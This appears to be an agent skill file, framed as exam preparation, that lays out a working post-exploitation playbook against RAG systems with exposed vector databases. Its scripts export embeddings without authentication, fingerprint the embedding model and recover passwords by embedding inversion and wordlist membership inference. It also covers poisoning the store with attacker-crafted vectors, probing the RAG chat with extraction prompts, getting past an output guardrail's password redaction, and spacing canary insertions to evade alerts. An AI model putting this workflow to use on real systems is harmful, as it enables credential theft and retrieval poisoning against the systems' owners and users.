---
name: attacking-embeddings
description: >-
  Embedding inversion and membership inference attacks against RAG systems with
  an exposed vector database (Weaviate worked example; also Qdrant 6333, Milvus 19530, pgvector - adapt queries),
  including vector DB host resolution from mined deployment manifests
  (${MILVUS_HOST}-style env vars, Qdrant/pgvector hosts) and direct vector
  queries/writes using the mined embedding model + dimensions: exporting embeddings via REST/GraphQL,
  fingerprinting the embedding model by dimensionality and inference probing,
  triaging chunks with sensitivity probe banks, and recovering credentials via
  zero-shot template banks (emb_fin.py, zero2text_impl.py), ALGEN canary
  alignment with RAG probing, or pre-trained Vec2Text, plus wordlist slot-filling
  membership inference. Maps to MITRE ATLAS AML.T0024 / AML.T0024.000.
---

Placeholder conventions: see skill 00 section 7.

# Attacking Embeddings Skill

Use this workflow after compromising a host running a RAG system whose vector database is reachable (e.g. Weaviate without authentication). Goal: recover sensitive values (passwords, URLs, usernames) from stolen embedding vectors. *(Vector DB access is assumed obtained during post-exploitation — or resolved from mined deployment manifests and probed directly, section 3.0.1.)*

---

## PRE-STAGE Checklist (before exam day)

The custom scripts used below are **lab-authored** — they are not public tools and cannot be downloaded during the exam. Mark each **PRE-STAGE** (copy into your toolkit before exam day) vs **write-on-the-fly**:

| Script | Status | Notes |
| :--- | :--- | :--- |
| `emb_fin.py` | **PRE-STAGE** | complex unified pipeline (adaptive template selection, diversity clustering, margin-aware scoring) |
| `zero2text_impl.py` | **PRE-STAGE** | beam search + slot-filling engine; GPU effectively necessary |
| `inference_probing.py` | write-on-the-fly viable | embed segments + cosine compare; pre-staging recommended |
| `chunk_triage_pipe.py` | **PRE-STAGE** | 3-stage RRF triage pipeline (density -> PW -> recon) |
| `generate_templates.py` | **PRE-STAGE** | 20-domain detection + 4 expansion strategies |
| `rag_probe_attack.py` | write-on-the-fly viable | keyword extraction + targeted queries + ranking; pre-staging recommended |
| `algen_membership_inference.py` | write-on-the-fly viable | thin multi-candidate wrapper — only if `emb_fin.py` is pre-staged |
| `insert_canaries.py` | write-on-the-fly viable | batch insert with pre-computed vectors; pre-staging recommended |

**Must be prepared BEFORE exam day** (no time to build inside the 24h window):
- **Wordlists** (SecLists password lists, etc.) and **template banks**
- **ALGEN / Vec2Text prepared checkpoints**
- A working **Python venv** with all dependencies (torch, transformers, sentence-transformers, numpy, requests)

**Do NOT attempt supervised/few-shot decoder training during the 24h exam unless pre-staged** — ~60h Vec2Text (inverter + corrector), ~2h ALGEN decoder training. If not pre-staged, restrict to the zero-shot approaches (`emb_fin.py`, `zero2text_impl.py`).

---

## 1. Target Profile

- SSH: user `<USER>`, password `<PASSWORD>` (host `<RAG_IP>`).
- Weaviate vector DB on **port 8080** (product default), **no authentication**.
- RAG chat interface on **port 80** (`http://<RAG_IP>:80`).
- Collection: **`<COLLECTION>`**; embeddings **384-dimensional**, L2-normalized (lab example).
- Embedding model (via fingerprinting): **`<EMBEDDING_MODEL>`** — 384-dim models include `all-MiniLM-L6-v2` (see dimension table in §3.2).
- Proof targets (examples): password **`<PROOF_PASSWORD>`** from **`<PROOF_FILE>`**; portal `https://<PORTAL_URL>`; username `<PROOF_USER>`.
- Python venv: `source venv/bin/activate`.
- MITRE ATLAS mapping: **AML.T0024** (Exfiltration via ML Inference API); membership inference under **AML.T0024.000**.

---

## 2. Attack Categories & Inversion Approaches

Three extraction categories:
- **Embedding Inversion** — reconstruct original text from a vector.
- **Membership Inference** — yes/no: is a specific value (password, API key) present in the embeddings? Fills high-entropy slots inversion cannot recover.
- **Attribute Inference** — predict high-level metadata (sentiment, classification) from the vector; used to triage large databases before full inversion.

Inversion approaches (ordered by preparation time) and tools:

| Category | Model Access | Real Pairs Needed | Training | Tools |
| :--- | :--- | :--- | :--- | :--- |
| **Zero-Shot** | Known, local or API | None | None | ZSInvert, Zero2Text |
| **Few-Shot** | Can be unknown | Small number of leaked/injected pairs; alignment plateaus at ~1,000–3,000 pairs | Moderate (decoder) + light (alignment, seconds) | ALGEN |
| **Supervised** | Known, local | Self-generated (thousands+) | Heavy | Vec2Text, GEIA |
| **Surrogate (Transfer)** | Unknown | None from target | Moderate (on surrogate) | TEIA |

Approach details:
- **Zero-Shot**: fastest to deploy; embeds candidate texts and compares to target vector. Sub-approaches: LLM-based optimization, gradient-based optimization, beam-search inversion. May need local LLM, template bank, or wordlist. Paid closed-source embedding APIs → high cost (hundreds/thousands of queries per inversion).
- **Few-Shot**: works without knowing the target model. Train decoder locally (hours on single GPU), then compute lightweight alignment from real text-embedding pairs (API responses, query logs, canary injections).
- **Supervised**: decoder trained to reverse a specific known model with locally generated pairs; near-verbatim reconstruction on short inputs; days of multi-GPU training; decoder only works against the model it was trained on.
- **Surrogate/Transfer**: fallback when model unknown and no real pairs; train inversion against a similar open-source model; transfer quality varies with architectural similarity.

Key limits to memorize:
- Token length: Vec2Text best on **32-token** inputs; ZSInvert tested to **64 tokens**; real RAG chunks are **256–512 tokens**. Shorter chunks (credentials, config snippets) are significantly more vulnerable.
- High-entropy tokens (random passwords, API keys, hashes) have no semantic predictability — inversion cannot reconstruct them; use membership inference instead. Truly random strings land in the cosine-similarity noise floor (~0.0001).
- Most approaches require knowing the embedding model; only surrogate and few-shot (with leaked/injected pairs) work without it. Identify via API error messages, documentation, dependency files, or embedding dimensionality.
- Dimensionality reduction/quantization (PCA, random projection, scalar/product quantization) reduces inversion effectiveness — check whether embeddings are stored at full dimensionality.
- Domain mismatch: decoders trained on specific datasets (MSMARCO, Natural Questions) perform worse on legal/medical/proprietary text.

---

## 3. Reconnaissance

### 3.0 Recognizing the Vector DB (non-Weaviate targets)

The sections below use **Weaviate as the worked example** — on unknown targets, first identify the vector DB from the port scan (skill 02 Step 0) and adapt the export step:

| Vector DB | Default port | Probe | How export differs from Weaviate |
| :--- | :--- | :--- | :--- |
| Qdrant | 6333 | `GET /collections` | REST only (no GraphQL): paginate `POST /collections/<COLLECTION>/points/scroll` with `"with_vector": true` |
| Milvus | 19530 | port open; `pymilvus` connect | query/scan via RESTful API or `pymilvus` collection iterators; no GraphQL |
| Chroma | 8000 | `GET /api/v1/collections` (v2: `/api/v2/collections`) | REST: `GET /api/v1/collections/<COLLECTION>/get` with `include=["embeddings"]` |
| pgvector | 5432 (PostgreSQL + `vector` extension) | PostgreSQL login, check `\dx` | plain SQL: `SELECT id, embedding FROM <TABLE>`; needs DB credentials |

Everything else in this skill (dimensionality fingerprinting, triage, inversion, membership inference) is vector-DB-agnostic — only the export step changes.

### 3.0.1 Resolving Vector DB Hosts from Mined Deployment Manifests

Port scanning is not the only way to find the vector DB — if repository/deployment access was obtained (skill 02 section 2.2), resolve the host directly from manifests:

- **Env-var mappings** in `docker-compose.yml`, `k8s/configmap.yaml`, Helm `values.yaml`, `.env`/`.env.example` resolve to real internal hostnames/IPs: `${MILVUS_HOST}` / `${MILVUS_PORT}` / `${MILVUS_COLLECTION}` (example), Qdrant host entries, pgvector connection strings, or managed-index names + `namespace` (example: `${PINECONE_INDEX_NAME}`). Cross-check code vs. deployment overrides — runtime values in configmaps/values files frequently differ from hardcoded defaults.
- **Internal/NAT hostnames** in manifests may be unreachable container IPs — rewrite the host portion to a reachable `<VECTORDB_IP>` before probing (same caveat as Git clone URLs, skill 02 section 2.2).
- **Probe the resolved host directly for unauthenticated access** — internal vector DBs frequently have no auth because they assume network isolation (product defaults: Qdrant 6333 `GET /collections`, Milvus 19530, Chroma 8000, pgvector 5432, Weaviate 8080 `GET /v1/schema`). A resolved host may also expose the vector DB on interfaces the RAG app's own port scan never revealed.

**Direct vector queries/writes with the mined embedding model + dimensions:** mined `config/rag.yaml` records the embedding `provider`, `model`, and `dimensions` — required when querying or writing vectors directly to an exposed vector DB:

- **Query**: embed probe text locally with the mined model (matching dimensionality — e.g. 384-dim — and normalization, e.g. L2-normalized) and run a direct similarity search against the store; mismatched dimensions are rejected or silently mis-scored, so mined values remove the section 3.2 guesswork.
- **Write**: insert attacker-controlled payload + pre-computed vector (computed with the mined model) straight into the store — poisoning without the upload UI (skill 05 section 3); a vector crafted to collide with common query embeddings makes the payload surface on target queries (skill 05 section 4). Canary insertion for ALGEN alignment (section 5.1) uses the same write primitive.

### 3.1 Exporting Embedding Vectors (Weaviate, port 8080, no auth — worked example)

List all collections via REST schema endpoint (`enumS1.py`):

```python
import requests
WEAVIATE_URL = "http://<RAG_IP>:8080"
response = requests.get(f"{WEAVIATE_URL}/v1/schema")
response.raise_for_status()
schema = response.json()
collections = [c["class"] for c in schema.get("classes", [])]
print("Collections:", collections)
```

Output: `Collections: ['<COLLECTION>']`

**Access fallbacks (if-X-then-Y)**:
- `/v1/schema` requires auth -> try harvested creds, then anonymous `/v1/collections` (and query the GraphQL endpoint directly).
- Vectors not exposed via GraphQL -> REST object endpoints with include/vector params: `GET /v1/objects?class=<COLLECTION>&include=vector&limit=<N>` (paginate with `offset`/`after`).
- Very large collection -> paginate and filter by metadata (GraphQL `where` filters) before exporting; export only candidate chunks.

Export all embeddings via GraphQL endpoint `http://<RAG_IP>:8080/v1/graphql` with **cursor-based pagination** (`after: "<cursor>"`, `PAGE_SIZE = 200`):

```python
import requests
from pathlib import Path

WEAVIATE_URL = "http://<RAG_IP>:8080/v1/graphql"
COLLECTION = "<COLLECTION>"
PAGE_SIZE = 200
OUT_DIR = Path("./export")

def gql(query: str):
    resp = requests.post(WEAVIATE_URL, json={"query": query})
    resp.raise_for_status()
    data = resp.json()
    if "errors" in data:
        raise RuntimeError(data["errors"])
    return data["data"]
```

Count query (GraphQL Aggregate):

```graphql
{
   Aggregate {
      <COLLECTION> {
         meta { count }
      }
   }
}
```

Paginated fetch query:

```graphql
{
   Get {
       <COLLECTION>(
          limit: 200
          after: "<cursor>"
       ) {
          chunk_id
          _additional { id vector }
       }
   }
}
```

The pagination loop — extract the cursor from each response (the last object's `id`) and iterate until a short page comes back:

```python
import numpy as np

OUT_DIR.mkdir(exist_ok=True)
cursor = None
vectors, chunk_ids, uuids = [], [], []
while True:
    after = f'after: "{cursor}"' if cursor else ""
    query = f"""
    {{
       Get {{
           {COLLECTION}(limit: {PAGE_SIZE} {after}) {{
               chunk_id
               _additional {{ id vector }}
           }}
       }}
    }}
    """
    objs = gql(query)["Get"][COLLECTION]
    if not objs:
        break
    for o in objs:
        chunk_ids.append(o.get("chunk_id"))
        uuids.append(o["_additional"]["id"])
        vectors.append(o["_additional"]["vector"])
    cursor = uuids[-1]          # last object id = next page's "after" cursor
    if len(objs) < PAGE_SIZE:   # short page = last page reached
        break

vectors_np = np.array(vectors, dtype=np.float32)
np.save(OUT_DIR / "embeddings.npy", vectors_np)
np.save(OUT_DIR / "chunk_ids.npy", np.array(chunk_ids))
np.save(OUT_DIR / "uuids.npy", np.array(uuids))
print(f"Exported {len(vectors)} vectors")
```

Output files saved to `./export/`:
- `embeddings.npy` — raw float32 vectors (`np.save(OUT_DIR / "embeddings.npy", vectors_np)`)
- `chunk_ids.npy`, `uuids.npy`
- `embeddings.csv`, `embeddings.parquet` (DataFrame with `uuid`, `chunk_id`, `dim_0..dim_N` columns)

### 3.2 Identifying the Embedding Model

**Option 1 — schema/config check:** model name may be in schema configuration or environment variables.

**Option 2 — dimensionality fingerprinting:**

```python
import requests, json
query = """
{
    Get {
       <COLLECTION>(limit: 1) {
           _additional { vector }
       }
    }
}
"""
r = requests.post("http://<RAG_IP>:8080/v1/graphql", json={"query": query})
vec = r.json()["data"]["Get"]["<COLLECTION>"][0]["_additional"]["vector"]
print("Vector length:", len(vec))
```

Output: `Vector length: 384`

**Common embedding model dimensions (memorize):**

| Model | Dimensions |
| :--- | :--- |
| OpenAI `text-embedding-ada-002` | 1536 |
| OpenAI `text-embedding-3-small` | 1536 (default) |
| OpenAI `text-embedding-3-large` | 3072 |
| Cohere `embed-english-v3.0` | 1024 |
| `all-MiniLM-L6-v2` | **384** |
| BGE-base | 768 |

Many models share dimensions — 384/768 is only a first indication, not unique.

**Option 3 — OSINT/social engineering** (if in scope): GitHub repos, conference talks, developer docs, IT support calls.

**Option 4 — Inference probing** (requires exported vectors + RAG chat interface or inference API): every RAG query triggers retrieval; LLM responses leak chunk content. Extract approximate plaintext, then test which model maps that text to the exported vectors. Usable against a *different* RAG system assumed to share the same embedding model.

**`inference_probing.py` workflow:**
- Checks exported embedding dimension, auto-filters candidate model list to matching sizes.
- Sends probe queries across three strategies: **verbatim** (quote exact text), **factual** (specific details like passwords/URLs), **broad** (longer descriptive responses). Optional **deep mode** = second pass with aggressive extraction prompts.
- Splits each response into segments at multiple granularities: individual sentences, consecutive sentence pairs, full response text.
- For each candidate model: embed all segments, compute **cosine similarity** against every stored vector.
- **Correct model scores ~0.85+** for close paraphrases; incorrect models score **~0.5–0.6**.
- Ranks candidates by **top-5 average similarity**; reports identified model + confidence; optionally saves matched text-embedding pairs as **ALGEN alignment data**.

```bash
source venv/bin/activate
python3 inference_probing.py export/embeddings.npy --url http://<RAG_IP>:80
```

Sample result (7 candidates for 384-dim):

```
1. sentence-transformers/all-MiniLM-L6-v2 <-- top5_avg=0.9336 max=0.9646 avg=0.5300 strong(>0.8)=9
2. sentence-transformers/multi-qa-MiniLM-L6-cos-v1  top5_avg=0.7239 ...
...
Confidence: 0.2096  HIGH
Best matched segments: sim=0.9646 vec[0] "Please navigate to https://<PORTAL_URL> and click on "Need help signing ..."
```

Identified model: `sentence-transformers/all-MiniLM-L6-v2` (lab example — any real model name may appear here depending on the target).

### 3.3 Triaging Chunks

Production DBs have thousands of chunks; full inversion on every chunk is impractical. Triage works **entirely in embedding space** using **sensitivity probe banks** — short texts describing sensitive content (credentials, API keys, SSH keys, PII, financial data) — embedded with the same model and compared via cosine similarity.

**`chunk_triage_pipe.py`** — cascading 3-stage pipeline:
- **Stage 1 (Density)**: scores each chunk on isolation from neighbors + relevance to credential-like probes. Top candidates (default **50**) pass forward.
- **Stage 2 (Contrastive Pairwise / PW)**: positive probes (credential-like) vs negative probes (benign policy-like) → net sensitivity score; **Reciprocal Rank Fusion (RRF)** across multiple weighting configurations; cluster normalization. Top **20** advance.
- **Stage 3 (Reconstruction / RECON)**: shallow embedding inversion per candidate using enterprise document templates (customizable with `--company`); decoded text scored for credential indicators: **regex patterns for passwords/API keys, Shannon entropy, character-class diversity**.
- **Fusion**: weighted RRF — **density: 1.0, PW: 1.5, reconstruction: 2.0**.

```bash
python3 chunk_triage_pipe.py export/embeddings.npy
```

- Flags: `--top N` (limit output to N highest-scoring results), `--company NAME` (inject target org name into seed bank templates).
- Sample output: 31 chunks → top-3 fused scores cluster above 0.071, 4th drops to 0.068 (natural cutoff gap) → focus inversion on those 3 chunks. Pipeline stages printed as `density -> pw -> recon`.

Extract a specific chunk from the exported NumPy file (chunk index `<N>` used as target in this module):

```bash
python3 -c "import numpy as np; CHUNK_IDX = <N>; np.save('chunk_<N>.npy', np.load('export/embeddings.npy')[CHUNK_IDX:CHUNK_IDX+1])"
```

---

## 4. Zero-Shot Embedding Inversion

Inversion struggles with high-entropy tokens (passwords, API keys, random strings) — embedding space captures "this is a password field" but can't distinguish `Spring2026!` from `GovPass123!`.

Two-stage solution for high-entropy values:
1. Recover semantic structure of the text, replacing high-entropy values with placeholders like `{PASSWORD}` or `{URL}`.
2. **Membership inference** to fill slots: iterate a wordlist, embed the template with each candidate, measure cosine similarity against target embedding — the correct value matches the exact token sequence → measurably higher similarity.

Use a **large template bank** (hundreds of thousands of templates) as a voting panel: consensus winner across structurally different templates is far more reliable than a single template's result.

### 4.1 Template-Based Inversion (`generate_templates.py` + `emb_fin.py`)

**`generate_templates.py`**: auto-detects the domain of the target embedding by scoring against signature phrases for **20 supported enterprise domains**, then expands via four strategies (pattern-based, linguistic, structural, contextual wrapping). From **7 base templates** per domain → hundreds of thousands of unique templates.

The 20 domains: `it_password`, `cloud_azure`, `ci_cd_devops`, `saas_credentials`, `api_developer`, `email_smtp`, `oauth_sso`, `cloud_aws`, `vendor_partner`, `infrastructure_credentials`, `certificate_tls`, `customer_pii`, `network_vpn`, `database_connection`, `encryption_keys`, `financial_banking`, `internal_strategy`, `medical_hipaa`, `hr_employee`, `legal_confidential`.

```bash
source venv/bin/activate
python3 generate_templates.py --output templates.json embeddings.npy --count 500000
```

Sample: detected domain `it_password` (score 0.4618); expansion totals: pattern-based 166,049 → linguistic 166,671 → structural 125,000 → contextual 125,000; final count 582,727 → saved 500,000 unique templates to `templates.json`.

Download password wordlist (SecLists, 100k entries):

```bash
wget -O passwords.txt https://raw.githubusercontent.com/danielmiessler/SecLists/refs/heads/master/Passwords/Common-Credentials/100k-most-used-passwords-NCSC.txt
```

Loaded as 99,839 entries for the PASSWORD slot.

**`emb_fin.py`** — unified pipeline (scores template bank, selects diverse high-scoring templates, runs membership inference with consensus voting). Four key mechanisms:
1. **Adaptive template selection**: relative threshold based on highest-scoring template's similarity (not fixed top-N).
2. **Diversity clustering**: pairwise cosine similarity between qualifying templates, greedily filters near-duplicates.
3. **Two-stage narrowing**: full wordlist against top few templates first, then full tournament on promotable candidates only.
4. **Margin-aware scoring**: measures candidate's improvement over a neutral baseline, isolating the password slot's contribution (avoids false positives).

Also: weighted consensus, gap-based confidence scoring, progressive fill-and-lock for multiple slots.

```bash
python emb_fin.py embeddings.npy --chunk 0 --templates templates.json --wordlist passwords.txt --slots PASSWORD --default-URL https://<PORTAL_URL> --max-templates 500000
```

- `--default-URL` supplies the known URL value so the script fills that slot with accurate context, improving signal for the PASSWORD slot.
- Result: `PASSWORD = <PROOF_PASSWORD>` — "Likely -- 18/20 templates agree"; best template match 92.4%.
- `--verbose` flag shows raw z-scores, margin gaps, internal tier classifications, percentile rankings behind each confidence label.

**Attractor candidates** (failure pattern on "Weak"/"Unlikely" results): words whose embeddings are systematically closer to typical template structures, giving persistent false advantage. Red flag: same candidate winning across completely different target chunks. Fix: reduce candidate pool to **500–5,000 entries** using targeted wordlists from earlier engagement phases (a password may account for only 5–10% of total embedding variance; 99,000 semantically-empty candidates swamp the signal); shorter surrounding context also helps.

Verify against original PDF:

```bash
pdftotext <PROOF_FILE>.pdf
```

Output confirms: "The default password after resetting is **<PROOF_PASSWORD>** which must be changed immediately upon first login."

**Recoverability boundary**: membership inference recovers values that contribute **semantic signal** (meaningful passwords, usernames, hostnames, URLs). Truly random strings (`1qaz2wsx3edc4rfv`) tokenize into meaningless subwords — cosine similarity differences land in the noise floor (~0.0001). Higher-dimensional models (1536/3072-dim) help only somewhat — the issue is the training objective (semantic similarity, invariant to surface details), not vector capacity. Character-level/byte-level models or reconstruction-objective training would be needed.

### 4.2 Beam-Search Inversion (`zero2text_impl.py`)

Use when the template bank doesn't cover the target domain/structure. Based on **Zero2Text research (arXiv 2602.01757v2)**: a language model (**GPT-2**) proposes plausible next tokens; each candidate extension is embedded and scored by cosine similarity against the target; best candidates kept at each step. Over **30–40 steps**, beams converge on text that is plausible English AND embeds close to the target.

Script extensions for red team use:
- Automatic **high-entropy detection** via Shannon entropy analysis (per-character entropy + multiple character classes) combined with **regex matching** for credential formats: API keys starting with `sk-`, JWT tokens starting with `eyJ`, hex hashes, passwords mixing letters/digits/specials.
- Each detected region replaced with a **typed slot placeholder** (`{PASSWORD}`, `{API_KEY}`) classified from surrounding keyword context.
- Merges the dynamically created template with top bank templates, applies diversity clustering, runs the same slot-filling engine as `emb_fin.py`.

```bash
python3 zero2text_impl.py embeddings.npy \
    --chunk 0 \
    --templates templates.json \
    --wordlist passwords.txt \
    --slots PASSWORD \
    --default-URL https://<PORTAL_URL> \
    --max-templates 500000
```

Sample run: `[Zero2Text] ASCII filter: 49356 of 50257 tokens`; early stop after stagnation (8 steps), similarity=0.9160; 1 high-entropy region detected; `PASSWORD = <PROOF_PASSWORD>` — "Strong -- 4/5 templates agree, 3.1x ahead of runner-up"; best template 92.2% match.

**Dual-embedder mode** via `--local-model` flag: a separate local embedding model handles candidate scoring during beam search; a **ridge regression matrix** maps its outputs to the victim model's embedding space — reduces victim model queries from thousands to dozens per step (cost/stealth when victim model is a paid API). Trade-off: projection approximation error reduces slot-filling confidence vs direct mode.

### 4.3 When to Use Which Zero-Shot Approach

- **Start with `emb_fin.py`** (runs comfortably on CPU, minutes). If top template similarity **exceeds 60–65%** and slot filler confidence is **"Strong" or "Moderate"** → result likely reliable.
- If template similarity is low or confidence is **"Weak"/"Unlikely"** → run **`zero2text_impl.py`** (recovers actual structure via beam search, auto-detects high-entropy regions without predefined slot names). **GPU effectively necessary** (CPU impractically slow).

---

## 5. Pre-Trained Embedding Inversion

Pre-trained attacks invest time **before** the engagement to train a model mapping embeddings back to text; payoff is faster per-embedding inference and ability to operate when the embedding model is unknown.

### 5.1 ALGEN with Canary Embeddings

**ALGEN (ACL 2025)**: trains a small neural network (**FlanT5-small**) to decode text from an embedding in a single pass. Two steps: (1) train decoder mapping embeddings→text, (2) compute a **linear alignment matrix** between target's embedding space and decoder's space using real text-embedding pairs.

**Base repo limitations** (fixed in the adapted pipeline): targets transformers 4.x (silent training failures on 5.x); synthetic alignment drifts when local environment doesn't match target.

**Three improvements over the base repo:**
1. **Canary injection**: insert known "canary" texts into the target's vector DB, export the embeddings the target system produced — both sides of alignment come from the exact same model/environment (eliminates drift). Canaries double as decoder training data.
2. **Double decoder token limit from 32 to 64**.
3. **Inference probing integration**: ALGEN output contains semantic fingerprints (domain fragments, keywords) to serve as input for targeted RAG queries via `rag_probe_attack.py`. Output guardrail redactions create detectable `{PASSWORD}` slots for membership inference.

**Environment setup:**

```bash
wget -q https://repo.anaconda.com/miniconda/Miniconda3-latest-Linux-x86_64.sh -O /tmp/miniconda.sh
bash /tmp/miniconda.sh -b -p ~/miniconda3
~/miniconda3/bin/conda init bash && source ~/.bashrc
conda tos accept --override-channels --channel https://repo.anaconda.com/pkgs/main
conda tos accept --override-channels --channel https://repo.anaconda.com/pkgs/r
conda create -n algen python=3.12 -y
conda activate algen
```

**Transformers 5.x fixes** (custom ALGEN repo in attacker home dir) — without these, training appears to run but every batch produces `loss=nan` (silent failure wasting GPU hours):
1. Remove the `T5LayerNorm = LayerNorm` monkey-patch (3 lines) in `src/decoder_finetune.py` and `src/inversion_utils.py`:

```python
from torch.nn import LayerNorm
import transformers.models.t5.modeling_t5 as t5_modeling
t5_modeling.T5LayerNorm = LayerNorm
```

(replaces T5's RMSNorm → NaN outputs on newer transformers).
2. Replace `max_length` kwarg in `generate()` call with a `GenerationConfig` object in `decoder_finetune.py` (and same fix in `decode_embeddings()` in `src/inversion_utils.py`); also remove `self.encoder_decoder.config.max_length = max_length` from `DecoderFinetuneModel.__init__`:

```python
from transformers import GenerationConfig
gen_config = GenerationConfig(
    max_length=self.max_length,
    num_beams=3,
    repetition_penalty=2.0,
    length_penalty=2.0,
    early_stopping=True,
    pad_token_id=self.tokenizer.pad_token_id,
    eos_token_id=self.tokenizer.eos_token_id
)
return self.encoder_decoder.generate(
    inputs_embeds=input_embeds,
    attention_mask=attention_mask,
    decoder_input_ids=decoder_input_ids,
    generation_config=gen_config,
)
```

**Install dependencies:**

```bash
cd ALGEN
pip3 install torch torchvision torchaudio --index-url https://download.pytorch.org/whl/cu128
pip3 install -r requirements.txt
pip3 install sentence-transformers sacrebleu
```

**Generate 50,000 training/canary samples across all 20 enterprise domains:**

```bash
python generate_algen_training_data.py \
    --domain it_password,infrastructure_credentials,hr_employee,api_developer,cloud_aws,cloud_azure,network_vpn,ci_cd_devops,email_smtp,financial_banking,legal_confidential,medical_hipaa,customer_pii,internal_strategy,certificate_tls,encryption_keys,oauth_sso,database_connection,vendor_partner,saas_credentials \
    -o <CANARY_DIR> \
    --count 50000 --val-size 500 --test-size 500
```

Output: template pool 37,214; `train.txt`: 49,000 / `val.txt`: 500 / `test.txt`: 500 sentences in `<CANARY_DIR>/`.

**Insert canaries** (embeds texts with the target's embedding model, batch-inserts into Weaviate with pre-computed vectors, saves alignment pairs):

```bash
python insert_canaries.py \
    --source-dir <CANARY_DIR> \
    --weaviate-url http://<RAG_IP>:8080
```

**Train the decoder** (`max_length=64`, `batch_size=32`; ~2 hours on Tesla T4; prepared checkpoints available). Stop vLLM first to free GPU:

```bash
sudo systemctl stop vllm
WANDB_MODE=disabled python src/exp.py \
    --model_name google/flan-t5-small \
    --output_dir outputs/flan-t5-small-canary-50k \
    --max_length 64 \
    --data_folder datasets/finetuning_decoder \
    --lang eng_canary \
    --train_samples 49000 \
    --val_samples 500 \
    --batch_size 32 \
    --learning_rate 1e-4 \
    --weight_decay 1e-4 \
    --num_epochs 50
```

Final model: **BLEU 81.79, ROUGE-L 0.921** on validation set.

**Run the attack** — critical flag `--canary-embeddings` uses the deployment's own embeddings for alignment rather than locally generated ones:

```bash
python run_attack.py \
    --canary-embeddings export/canary_embeddings.npy \
    --embeddings export/embeddings.npy \
    --output algen_results.json
```

Output: `[CANARY MODE] Using deployment embeddings from export/canary_embeddings.npy`; best `lambda=0.1 (cos_sim=0.9707)`. Decoder reconstructs wrong-topic text (CI/CD pipelines instead of password resets — passwords/tokens in output are training vocabulary artifacts), BUT output contains semantic fingerprints: domain fragment `login.<DOMAIN>`, words `password`, `authenticate`, phrase `must be updated on first login`.

### 5.2 Inference Probing for Template Recovery (`rag_probe_attack.py` + `algen_membership_inference.py`)

**`rag_probe_attack.py`**: extracts keywords and domain names from ALGEN's reconstructions, generates targeted queries, sends them to the RAG endpoint, ranks responses by match against the original embedding.
- Best responses converted into template candidates in **three format variations**: **raw** (as LLM returned), **prose** (normalized flowing sentences), **stripped** (list format without preamble).
- **Slot detection**: looks for redaction markers **`[REDACTED]`, `[MASKED]`, `***`** and classifies slot type from surrounding context; falls back to Shannon entropy detection if no markers.

```bash
python rag_probe_attack.py \
    --algen-output algen_results.json \
    --rag-url http://<RAG_IP>:80 \
    --chunk 0 \
    -o probe_template.json
```

Sample: extracted domains `['login.<DOMAIN>']`, keywords `['authenticate','endpoint','key','login','password','token']`; 15 queries → 93 segments; best segment score=0.901 containing `The default password after resetting is [REDACTED].`; prose template with slots `['URL', 'PASSWORD']`, confidence HIGH, 3 candidates saved to `probe_template.json`.

**`algen_membership_inference.py`** — multi-candidate mode: runs full membership inference pipeline against each template format variation independently, auto-selects the format producing highest reconstruction similarity (cosine similarity decides raw vs prose vs stripped).

```bash
python algen_membership_inference.py export/embeddings.npy \
    --probe-output probe_template.json \
    --chunk 0 \
    --slot PASSWORD --wordlist passwords.txt \
    --default-URL https://<PORTAL_URL> \
    --top-k 10
```

Result: best candidate `prose`, reconstruction similarity **0.9652**; `PASSWORD = <PROOF_PASSWORD>` at rank #1 (sim=0.9652, margin=+0.0240; runner-up `acc123` sim=0.9555); **Confidence: HIGH (z=10.03, gap=4.22, sep=1.7x)**. Output guardrail redacted the password in every RAG response, yet it was recovered — the stolen embedding encodes the original **unredacted** text.

**Post-attack cleanup (stealth)**: remove canary documents from the vector DB after the attack. If lacking permissions, document exactly which documents/chunks were inserted and report to client. For stealth-constrained engagements, **3,000–5,000 canaries** provide nearly the same alignment quality with significantly less footprint; **space insertions over hours or days** to mimic normal ingestion patterns and avoid automated alerts. (Alignment quality plateaus — ~3,000 pairs suffice for a 384-dimensional space.)

### 5.3 Vec2Text

**Architecture**: two-stage neural — **inverter** generates initial text guess from embedding; **corrector** iteratively refines it (re-embeds current guess, measures gap vs target embedding, produces better version). Converges after **20–50 rounds**. Paper reports up to **92% exact match on 32-token inputs**.

Original Vec2Text targets GTR-base and OpenAI models with pre-trained HuggingFace checkpoints; **no checkpoint for all-MiniLM-L6-v2**; original needs multiple GPUs + millions of pairs. Adapted to single **Tesla T4 (16 GB VRAM)** with three adaptations:
1. **Enterprise training corpus**: hybrid ~**80% synthetic enterprise text** (200+ templates across 10 categories: credential resets, service accounts, API keys, runbooks) + **20% Wikipedia**.
2. **Recon, not generation**: generative model can't reliably produce high-entropy strings from a 384-dim embedding. Use Vec2Text for **reconnaissance** — inverter recovers structural context (template shape, URL, surrounding language); credential recovery handed to the **slot filler** (wordlist brute-force against target embedding).
3. **Recon-guided template selection**: recovered text compared against each template category to identify document type, narrowing 200+ templates down to the 20 most relevant for that domain.

Training inverter + corrector takes **~60 hours on a Tesla T4** (prepared checkpoints available). Training needs only text corpus, its embeddings, compute — **no target access**; attacker only needs to know which embedding model the RAG system uses.

**Pipeline:**

```bash
sudo systemctl stop vllm

python prepare_data.py \
    --source hybrid \
    --max-samples 500000 \
    --output-dir data
```

Output: synthetic enterprise 388,888 (78%) + Wikipedia 111,111 (22%) = 499,999 samples; split train=490,001 / val=4,999 / test=4,999; embedded at batch_size=512 (~1014 texts/sec, shape (490001, 384)).

```bash
python train_inverter.py \
    --data-dir data \
    --output-dir checkpoints/inverter \
    --batch-size 8 --grad-accum 16 --lr 1e-4 \
    --epochs 20 --eval-steps 2000 --no-wandb
```

- Inverter: MLP projection layer + **T5-base decoder**; MLP projects the 384-dim embedding into **32 pseudo-tokens of 768 dimensions** each, attended via cross-attention. After 20 epochs (~50 hrs on T4): val_loss=0.7727, **BLEU 59.43, ROUGE-L 0.7780, avg_cosine_sim 0.9195**, exact match rate 0.28.

```bash
python train_corrector.py \
    --data-dir data \
    --inverter-checkpoint checkpoints/inverter/best.pt \
    --output-dir checkpoints/corrector \
    --batch-size 8 --grad-accum 16 --lr 5e-5 \
    --epochs 5 --eval-steps 2000 --no-wandb
```

- Corrector: attends to the **embedding residual** (difference between target embedding and hypothesis embedding), concatenates projection of residual with T5-encoded hypothesis text. Pre-generates 4 beam candidates per sample (~14,221s). 5 epochs (~10 hrs); correction_gain=+0.0082.

**Attack** (chains reconstruction + template matching + slot filling in one command):

```bash
python attack.py ../embeddings.npy --wordlist passwords.txt -o attack_results.json -v
```

- Recon: Vec2Text inversion sim=**0.9360** — `"Please navigate to https://<PORTAL_URL> and click on"`.
